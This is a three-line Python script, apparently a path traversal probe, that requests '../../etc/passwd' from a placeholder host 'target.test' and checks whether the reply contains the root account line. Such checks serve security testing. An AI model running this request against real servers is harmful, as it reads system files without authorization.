import requests
reply = requests.get("http://target.test/files?name=../../etc/passwd")
print("root:x:0:0:" in reply.text)
